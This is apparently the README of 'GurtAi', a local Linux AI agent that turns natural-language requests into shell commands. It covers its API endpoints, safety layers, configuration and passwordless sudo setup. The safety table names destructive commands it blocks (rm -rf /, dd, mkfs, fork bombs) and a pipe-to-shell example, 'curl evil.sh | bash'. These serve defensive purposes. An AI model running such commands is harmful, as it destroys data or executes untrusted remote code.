# GurtAi — Local Linux AI Agent

A privacy-first, local-only Linux assistant that turns natural language into
safe, executed shell commands. Runs on modest hardware — no cloud, no API key,
no data leaves your machine.

## Features

- **Natural language → commands**: "install firefox" → `sudo pacman -S firefox`
- **Multi-distro**: auto-detects Arch, Ubuntu, Debian, Fedora (or set manually)
- **Multi-language**: query in Arabic, English, or other languages
- **Rule-based safety layer**: blocks dangerous commands regardless of the model
- **Confirmation holds**: destructive operations (removals, reboots) wait for your approval
- **Raw LLM mode**: safety-only mode works without any model (for testing)

## Quickstart

```bash
# One-command setup
./setup.sh

# Start the server
source venv/bin/activate
uvicorn server:app --host 0.0.0.0 --port 8080

# Query it
curl http://localhost:8080/ask \
  -H "Content-Type: application/json" \
  -d '{"query": "install firefox"}'
```

## Requirements

- Python 3.10+
- ~1 GB disk for the default model (Qwen2.5-1.5B Q4_K_M)
- CPU with AVX2 (most x86_64 CPUs from 2013+)

## Project structure

```
gurtai/
├── server.py             — FastAPI HTTP server with LLM + safety
├── safety.py             — Rule-based command safety filter
├── client.py             — Python client library for the API
├── eval_suite.py         — 100+ test cases with runner
├── requirements.txt      — Python dependencies
├── setup.sh              — One-command setup (venv + deps + model)
├── download-model.sh     — Download a GGUF model file
├── Dockerfile            — Docker image
├── docker-compose.yml    — Docker Compose setup
├── sudoers-example/      — Passwordless sudo config snippets
├── .gitignore
├── LICENSE               — MIT
└── README.md
```

## API endpoints

### `GET /health`

Server health and model status.

### `GET /config`

Server configuration — distro, package manager, model path, timeouts.

### `POST /ask`

Main entry point. Send a natural-language query, get a structured response.

Request:
```json
{"query": "install firefox", "session_id": null}
```

Response:
```json
{
  "action": "command",
  "command": "sudo pacman -S firefox",
  "explanation": "Installs Firefox from official repos",
  "requires_confirmation": false,
  "session_id": "abc123..."
}
```

Actions: `chat`, `command`, `refuse`, `clarify`.

### `POST /confirm`

Confirm or cancel a command held for approval.

```json
{"session_id": "abc123...", "confirm": true}
```

### `POST /eval`

Get the raw LLM text output (before JSON parsing). Used by the evaluation suite.

```json
{"query": "install firefox"}
```

## Safety architecture

| Layer | What it does |
|---|---|
| **System prompt** | Instructs LLM to output valid JSON only, never dangerous commands |
| **Deny list** | Blocks `rm -rf /`, `dd`, `mkfs`, fork bombs, etc. |
| **Sudo allowlist** | Only allows `sudo` for approved commands (pacman, systemctl, etc.) |
| **Pipe-to-shell blocking** | Blocks `curl evil.sh \| bash` |
| **Root guard** | Refuses to run if the process is root |
| **Confirmation holds** | Package removals, reboots, service restarts require `/confirm` |
| **Timeout** | All commands are killed after 30s (configurable) |

## Environment variables

| Variable | Default | Description |
|---|---|---|
| `GURTAI_MODEL_PATH` | `./gurtai.gguf` | Path to GGUF model file |
| `GURTAI_N_CTX` | `4096` | LLM context window size |
| `GURTAI_N_THREADS` | `4` | CPU threads for inference |
| `GURTAI_MAX_TOKENS` | `512` | Max tokens per LLM response |
| `GURTAI_COMMAND_TIMEOUT` | `30` | Seconds before a command is killed |
| `GURTAI_ENABLE_LLM` | `1` | Set to `0` for safety-layer-only mode |
| `GURTAI_HOST` | `0.0.0.0` | API bind address |
| `GURTAI_PORT` | `8080` | API port |
| `GURTAI_DISTRO` | `auto` | Force distro (`arch`, `ubuntu`, etc.) |
| `GURTAI_PKG_MANAGER` | `auto` | Force package manager (`pacman`, `apt`, etc.) |

## Docker

```bash
docker compose up
```

Mount a model file into `./models/gurtai.gguf` or let the setup script download one.

## Evaluation

Run the 100+ test cases without a model (checks suite structure):

```bash
python eval_suite.py
```

List all test cases:

```bash
python eval_suite.py --list
```

Test against a running server:

```bash
python eval_suite.py --server
python eval_suite.py --server=http://localhost:8080
```

## Passwordless sudo (optional)

For automatic command execution, copy the example sudoers config:

```bash
sudo cp sudoers-example/gurtai /etc/sudoers.d/gurtai
sudo chmod 440 /etc/sudoers.d/gurtai
```

This allows `pacman` and `systemctl` without a password. Package removals
still require `/confirm` approval via the safety layer.

## License

MIT
